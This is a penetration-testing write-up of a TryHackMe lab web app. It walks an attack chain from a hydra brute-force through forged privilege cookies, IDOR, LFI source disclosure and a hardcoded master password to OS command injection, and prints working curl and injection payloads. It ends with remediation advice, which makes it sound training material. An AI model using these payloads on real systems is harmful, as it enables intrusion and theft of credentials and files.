# From Credential Brute-Force to Remote Code Execution — Support Operations Panel

Black-box penetration test of an internal **Support Operations Platform** (TryHackMe room), simulating an external attacker with no prior credentials or access. Starting from nothing but the login form's own placeholder text, I brute-forced a valid low-privilege account, forged a client-trusted privilege cookie to reach a hidden administrator view, abused an Insecure Direct Object Reference (IDOR) to map out every account on the system, fuzzed for hidden directories to find a path-traversal Local File Inclusion (LFI) in a theming parameter that leaked raw PHP source — including a hardcoded master password — and finally used an unauthenticated OS command injection in an admin-only "System Diagnostics" feature to escalate all the way to root-level remote command execution.

*Kindly note that `[REDACTED]` below refers to the flag/credential values!*

---

## Attack Chain Summary

1. **Recon** → the login form's own `placeholder` attribute leaked a valid account email (`help@support.thm`)
2. **Credential Brute-Force** → `hydra` recovered the password for that account
3. **Broken Access Control / Cookie Forgery** → immediately after logging in, forged the `isITUser` cookie from its non-admin value to a pre-computed admin hash, reaching a hidden "Administrator Access Confirmed" view
4. **IDOR — Account Enumeration** → an insecure direct object reference at `/user/<id>` exposed the full list of user accounts on the platform (`specialadmin`, `it`, `help`, etc.)
5. **Directory Fuzzing** → mapped the full web root (`/skins`, `/includes`, `/layout`, `/js`, `info.php`, `config.php`, etc.), giving a target list to search for the LFI the room description hinted at
6. **LFI via Theme Selector** → `dashboard.php?skin=` is meant to load a CSS "skin" out of `/skins`, but actually resolves local filesystem paths (green.php, blue.php all stored on local filesystem) — used to leak the raw PHP source of `index.php`, `dashboard.php`, and the app's `config`
7. **Source Code Review** → Leaked `config` source revealed a hardcoded `$MASTER_PASSWORD`, and leaked `index.php`/`dashboard.php` source confirmed the client-trusted `isITUser` cookie logic
8. **Full Authentication Bypass** → Logged in as `specialadmin@support.thm` using the leaked master password, gaining genuine administrator access via a second, independent route
9. **Command Injection** → The admin-only "System Diagnostics" dropdown passes its value directly to a shell, with zero sanitization
10. **Full Compromise** → Chained injected commands to traverse the filesystem and read another user's flag file

---

## Methodology & Findings

### Step 1: Recon — Finding a Valid Email in the Login Form's Placeholder Text

- **Action:** Before touching any tooling, simply inspected the rendered login page itself.
- **Finding:** The email input field's own `placeholder` attribute displayed `help@support.thm` as example text — almost certainly meant as a harmless UX hint, but in practice a free, pre-validated username handed straight to an attacker:
  ```html
  <input type="email" name="email" class="form-control" placeholder="help@support.thm" required>
  ```
- **Why it mattered:** This single detail removed the need to guess or enumerate usernames at all — the brute-force in Step 2 could target this exact address from the very first attempt.

---

### Step 2: Credential Brute-Force — Cracking `help@support.thm`

- **Action:** Targeted the login form's POST endpoint directly with `hydra`, using the wellknown `rockyou.txt` wordlist against the email found in Step 1:
  ```bash
  hydra -l 'help@support.thm' -P ../Tools/wordlists/rockyou.txt 10.113.159.70 \
    http-post-form \
    "/:email=help%40support.thm&password=^PASS^:H=Cookie\: PHPSESSID=<session>:F=Invalid credentials" -f
  ```
- **Dead ends along the way:** Several other candidate accounts were tried first and burned significant time against the full 14.3M-entry wordlist without success — `help@support.thm` against a mistakenly-swapped target IP, then `specialadmin@support.thm`, then a bare `-P` run with no `-l` (immediately rejected by Hydra), then `specialadmin@support.thm` again against the correct IP, and finally `IT@support.thm` (case-sensitive guess) — all exhausted or manually aborted (`Ctrl+C`) without a hit, several hitting `[ERROR] all children were disabled due too many connection errors` from the sheer request volume.
- **Result:** The correctly-targeted run found a hit almost immediately:
  ```
  [80][http-post-form] host: 10.113.159.70   login: help@support.thm   password: [REDACTED]
  ```
- **Why this mattered:** This was the actual initial foothold for the entire engagement — every subsequent step was only reachable once logged in as this low-privilege "Helpdesk User" account.

---

### Step 3: Broken Access Control — Cookie Forgery

- **Action:** Logged in with the cracked credentials and immediately inspected the session cookies. Alongside the standard `PHPSESSID`, the application set a second cookie, `isITUser`, holding what looked like an MD5 hash. Testing showed it flipped between two fixed values depending on account privilege — strongly suggesting it was simply `md5("true")` / `md5("false")`. Confirmed by pre-computing it locally:
  ```
  echo -n "true" | md5sum
  → b326b5062b2f0e69046810717534cb09
  ```
- **Exploitation:** Replaced the session's genuine (non-admin) `isITUser` cookie value with this pre-computed admin hash and replayed the request:
  ```bash
  curl -X GET http://10.113.171.108/dashboard.php \
    -b "PHPSESSID=<helpdesk-session>; isITUser=b326b5062b2f0e69046810717534cb09"
  ```
- **Result:** The server unconditionally trusted the client-supplied cookie as truth, rendering the hidden "🎯 Administrator Access Confirmed" panel — no password cracking, IDOR, or source-code leak needed at all for this particular bypass.
- **Flag:** `THM{[REDACTED]}` *(awarded immediately upon the forged cookie rendering the admin panel — this was the very first flag obtained in the engagement, before any of the following steps)*

  ![Administrator Access Confirmed panel showing the first flag](Screenshots/Screenshot1.png)

---

### Step 4: IDOR — Enumerating Every Account on the Platform

- **Action:** With the same valid session, probed a user-lookup endpoint (`/user/<id>`) by simply incrementing the numeric ID — no authorization check tied the requested ID to the logged-in session's own identity. The pivot point was `/user/3`.
- **Finding:** Sequential IDs returned full account records, exposing the complete list of users on the platform (including `specialadmin@support.thm`, `it@support.thm`, and `help@support.thm` itself) — information that should have required administrative privileges to view, if it should have been exposed at all.
- **Why it mattered:** This confirmed the full account landscape, including `specialadmin@support.thm`, which later became directly useful once the master password surfaced (Step 8).

---

### Step 5: Directory Fuzzing — Mapping the Full Web Root

- **Action:** Ran a directory/file fuzzer (`ffuf`) against the web root with a `.php`-extension wordlist to map out content beyond the visible UI.
- **Finding:** The scan turned up far more than a single lead — a full picture of the application's file layout:
  ```
  /.php          (Status: 403) [Size: 279]
  /info.php      (Status: 200) [Size: 73313]
  /index.php     (Status: 200) [Size: 2591]
  /footer.php    (Status: 200) [Size: 1253]
  /skins         (Status: 301) [Size: 316]
  /includes      (Status: 301) [Size: 319]
  /layout        (Status: 301) [Size: 317]
  /js            (Status: 301) [Size: 313]
  /api.php       (Status: 302) [Size: 0]
  /logout.php    (Status: 302) [Size: 0]
  /config.php    (Status: 200) [Size: 0]
  /dashboard.php (Status: 302) [Size: 0]
  /server-status (Status: 403) [Size: 279]
  ```
- **Why it mattered:** This gave a concrete target list of every reachable `.php` endpoint and directory on the box — most importantly, confirmation that `/skins` existed as a real directory (backing the "Select Theme" feature already seen in the dashboard footer) and that an `info.php` disclosure page was reachable. The room's description had already hinted that an LFI was present somewhere, so this list became the search space for Step 6: rather than guessing blindly, each listed `.php` page was tried in turn with different query-string payloads to see which one, if any, actually behaved like a file-include sink.

---

### Step 5b: Reconnaissance — `phpinfo()` Disclosure (`info.php`)

- **Finding:** The dump confirmed several details that shaped the rest of the engagement:
  - `session.save_handler: files`, `session.save_path: /var/lib/php/sessions`
  - `disable_functions` was **empty** — no shell/exec functions were blocked
  - `open_basedir` was **unset** — no filesystem sandboxing restricting PHP's file access
  - `allow_url_include: Off` — ruled out remote-URL-based LFI-to-RCE, but local path traversal remained fully in play
- **Why it mattered:** Confirming `disable_functions` was empty told me that *if* a command-injection or RCE primitive surfaced later, nothing server-side would block it from actually executing.

---

### Step 6: LFI via the Theme Selector (`dashboard.php?skin=`)

- **Action:** With the full endpoint list from Step 5 in hand, and the room description confirming an LFI existed somewhere, systematically tried different query-string parameters against each discovered `.php` page looking for one that behaved like a file-include sink. Browsing straight to `/skins` (the directory from Step 5) returned a directory listing of files like `default.php`, `red.php`, `green.php`, `blue.php` — confirming each "theme" was really just a standalone PHP file on disk. Crucially, the dashboard's own "Select Theme" dropdown linked to `?skin=blue` **without** the `.php` extension, meaning the server was appending `.php` itself server-side rather than the client specifying a full filename — exactly the kind of string-concatenation pattern that makes path traversal possible.
- **Exploitation:** Using that insight, tried traversing up a directory and pointing at other filenames (still with no `.php` suffix, letting the server append it) and viewed the raw response source:
  ```
  view-source:http://10.113.171.108/dashboard.php?skin=../index
  view-source:http://10.113.171.108/dashboard.php?skin=../config
  ```
  `?skin=../index` worked on the first try — confirming the suspicion.
- **Why this worked:** The backend was almost certainly doing something equivalent to `include('skins/' . $_GET['skin'] . '.php')` with **zero sanitization** of the supplied value. Traversing up a directory and pointing at `index` or `config` caused PHP to `include()` that file by path, and — because `view-source:` was used instead of a normal navigation — the browser rendered the PHP tags as literal text instead of letting them execute, dumping the raw source instead of its rendered HTML.
- **Result:** Full plaintext PHP source of `index.php` (the login handler), the top of `dashboard.php` (the session/auth-check logic), and the app's `config` file were all disclosed using the same technique — confirming the LFI was a general-purpose arbitrary-file-read primitive, not a one-off trick.

---

### Step 7: Source Code Review — Finding the Trust Boundary and a Hardcoded Master Password

Analysis of the leaked files revealed the exact root causes of the privilege model, plus a critical secret hardcoded directly in the leaked `config` file:

**From the leaked `config` (via `?skin=../config`):**

![view-source of dashboard.php?skin=../config, revealing the hardcoded master password](Screenshots/Screenshot2.png)

```php
$MASTER_PASSWORD = 'support@110';

$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';
```

**From `index.php` (login handler):**
```php
if ($user['email'] === $email && $user['password'] === $password) {
    $_SESSION['loggedin'] = true;
    $_SESSION['user_id']  = $id;
    $_SESSION['admin']    = $user['admin'];

    setcookie(
        'isITUser',
        $user['admin'] ? md5("true") : md5("false"),
        time() + 3600,
        '/'
    );
    header('Location: dashboard.php');
    exit;
}
```

**From `dashboard.php` (session/auth-check):**
```php
session_start();
if (!isset($_SESSION['loggedin'])) {
    header('Location: index.php');
    exit;
}

$isIT = $_COOKIE['isITUser'] ?? md5("false");
$skin = $_GET['skin'] ?? 'default';
```

- **Root cause #1 — hardcoded master password:** A `$MASTER_PASSWORD` constant was defined in the application's own config file and (based on the platform's behavior) accepted as a universal override alongside, or instead of, each account's individual password — a textbook authentication-bypass backdoor baked directly into the source.
- **Root cause #2 — client-trusted privilege cookie:** This confirmed, in black-and-white source, exactly what Step 3's cookie forgery had already exploited empirically: the server computes `md5("true")` or `md5("false")` once at login time based on the real `admin` flag, hands that hash to the client as a plain, **unsigned** cookie, and then — critically — `dashboard.php` **never re-derives or verifies it against the session**. It simply reads whatever value the client *currently* sends back (`$_COOKIE['isITUser'] ?? md5("false")`), with a fallback only for when the cookie is entirely absent, not for when it's forged.
- **Also confirmed:** Passwords were compared with `===` against the backend's plaintext `$user['password']` — no hashing of any kind on the credential store.

---

### Step 8: Full Authentication Bypass — Logging In With the Master Password

- **Action:** Using the `specialadmin@support.thm` account email recovered earlier via the IDOR (Step 4), logged into the application with the leaked master password instead of a cracked/guessed real password:
  ```bash
  curl -X POST http://10.113.171.108/ \
    --data "email=specialadmin%40support.thm&password=support%40110" \
    -b "PHPSESSID=<session>"
  ```
- **Result:** The server accepted the master password as valid, issuing a **genuine** authenticated session with `$_SESSION['admin'] = true` and the real `isITUser=md5("true")` cookie set honestly by the server itself — full administrator access via a completely independent route from the cookie forgery in Step 3.
- **Why it mattered:** Two entirely separate root causes (a client-trusted cookie, and a hardcoded master password) independently granted the exact same administrator access — confirming defense-in-depth was absent at multiple layers, not just one.

---

### Step 9: Command Injection in "System Diagnostics"

- **Action:** The admin panel included a "System Diagnostics" dropdown (`<select name="sys">`) with options like `date` and `date +"%H:%M:%S"`, auto-submitting a POST on change.
- **Confirmation:** Submitted a raw form POST with an authenticated admin-privileged session:
  ```bash
  curl -X POST http://10.113.171.108/dashboard.php \
    -b "PHPSESSID=<admin-session>; isITUser=b326b5062b2f0e69046810717534cb09" \
    --data-urlencode 'sys=date; whoami'
  ```
  The response rendered the output of *both* commands inside a `<pre>` block — confirming the `sys` parameter is passed unsanitized straight into a shell (almost certainly `shell_exec()`/`system()`), with the predefined dropdown values acting as nothing more than UI decoration over a fully open injection point.
- **Key technical detail (process lifecycle):** Each submitted form spawns one single, short-lived shell process that dies the instant the command finishes — nothing persists between requests. This meant any navigation (`cd`) had to be chained with `;`/`&&` *inside the same payload* as the commands that needed to run from that new location, since a bare `sys=cd /some/path` on its own produces no visible output and has zero effect on the next request.

---

### Step 10: Full Compromise — Filesystem Traversal to Another User's Flag

- **Action:** Walked the filesystem outward from the web root using chained injected commands:
  ```bash
  curl -X POST http://10.113.171.108/dashboard.php \
    -b "PHPSESSID=<helpdesk-session>; isITUser=b326b5062b2f0e69046810717534cb09" \
    --data-urlencode 'sys=date;cd ../../../home; ls -la'
  ```
  revealing two local accounts: `qathm` (home directory **not** world-readable — `drwxr-x---`) and `ubuntu` (home directory world-readable — `drwxr-xr-x`).
- **Exploitation:** Targeted the world-readable `ubuntu` home directory directly:
  ```bash
  curl -X POST http://10.113.171.108/dashboard.php \
    -b "PHPSESSID=<helpdesk-session>; isITUser=b326b5062b2f0e69046810717534cb09" \
    --data-urlencode 'sys=date;cd ../../../home/ubuntu; ls -la; cat user.txt'
  ```
- **Result:** Full read access to `/home/ubuntu/user.txt`, confirming arbitrary command execution with filesystem read access well outside the web root.
- **Flag:** `THM{[REDACTED]}` *(contents of `/home/ubuntu/user.txt`)*

  ![Terminal showing the curl POST with the sys command injection payload and the resulting cat of user.txt](Screenshots/Screenshot3.png)

---

## Root Causes & Recommendations

| Finding | Root Cause | Fix |
| --- | --- | --- |
| Username disclosed via login form placeholder | Example/hint text (`placeholder="help@support.thm"`) doubled as a real, valid account identifier | Never use a real account's email/username as placeholder or example text in a UI; use a clearly fictitious example instead |
| Weak, brute-forceable password | `help@support.thm` used a common dictionary word (present in `rockyou.txt`); no complexity requirement enforced | Enforce strong password policies; consider breached-password checks against known dictionaries |
| No account lockout / rate limiting | Hydra was able to run 4,000+ login attempts/minute unthrottled for hours against the same account | Implement account lockout after N failed attempts and/or progressive rate limiting (e.g., exponential backoff, CAPTCHA) on the login endpoint |
| Broken access control on `isITUser` cookie | Privilege flag computed once server-side but trusted unconditionally from the client on every subsequent request, with no re-validation against the session | Never store authorization state in a client-readable/writable cookie; keep role/privilege checks entirely in server-side session state (`$_SESSION['admin']`), re-checked on every privileged action |
| Deterministic, guessable cookie value | `md5("true")` / `md5("false")` are fixed, publicly computable hashes with no secret/key involved | If a signed token is ever needed, use an HMAC with a server-side secret, not a bare hash of a public constant |
| IDOR on `/user/<id>` | Direct object ID in the URL with no authorization check binding the requested resource to the caller's own identity/role | Enforce server-side authorization on every object access (verify the requesting session is permitted to view that specific record, not just that it's authenticated at all) |
| Exposed `phpinfo()` page (`info.php`) | Debug/info page left accessible in a production-style deployment | Remove `phpinfo()` calls entirely outside of local dev; restrict via web server config if ever needed |
| LFI via `dashboard.php?skin=` | User-controlled value concatenated directly into an `include()` path | Use a strict allow-list of known skin names mapped to fixed file paths; never concatenate user input into a filesystem path |
| Plaintext PHP source disclosure | Same LFI combined with `view-source:` bypassing PHP execution | Fixing the LFI prevents this entirely; defense-in-depth: disable directory/file access outside the intended include root (`open_basedir`) |
| Hardcoded master password (`$MASTER_PASSWORD`) in `config` | Universal authentication-bypass backdoor shipped directly in application source | Never implement a master/backdoor password of any kind; remove entirely. If a break-glass mechanism is truly required, use short-lived, audited, per-incident credentials — never a static value in source |
| Plaintext password comparison | No hashing algorithm applied to stored credentials | Hash with bcrypt/argon2 + per-user salt before storage; compare with `password_verify()` |
| OS Command Injection in `sys` parameter | Raw user input passed directly to `shell_exec()`/`system()` | Never pass user input to a shell; if system commands are unavoidable, use a strict allow-list of fixed commands with no user-controlled arguments, or safe APIs (`escapeshellarg()` at minimum, allow-list ideally) |
| Missing `disable_functions` / `open_basedir` hardening | No defense-in-depth restricting what PHP code can execute or access | Set `disable_functions` to block `exec`, `shell_exec`, `system`, `passthru`, etc. wherever not explicitly required; confine `open_basedir` to the minimum necessary directory tree |

---

## A Note on Process

This writeup presents the attack chain in its clean, final form, but getting there was far from a straight line. A good chunk of the LFI/path-traversal step in particular involved real trial and error before landing on a working payload — including attempts at shell-style `~` home-directory shorthand (e.g. `skin=/~/ubuntu/user.txt.php`), which PHP's `include()` simply doesn't interpret and so just rendered the normal dashboard with no source disclosure. Narrowing in on the working `?skin=../index` / `?skin=../config` traversal took cross-referencing public writeups, asking AI assistants for ideas on alternate traversal syntax, and watching walkthrough videos for inspiration when stuck. None of that is a weakness to hide — it's the normal, honest reality of black-box testing against an unfamiliar target, and it's worth documenting so the methodology reads as it actually happened rather than as a tidy, idealized retelling.
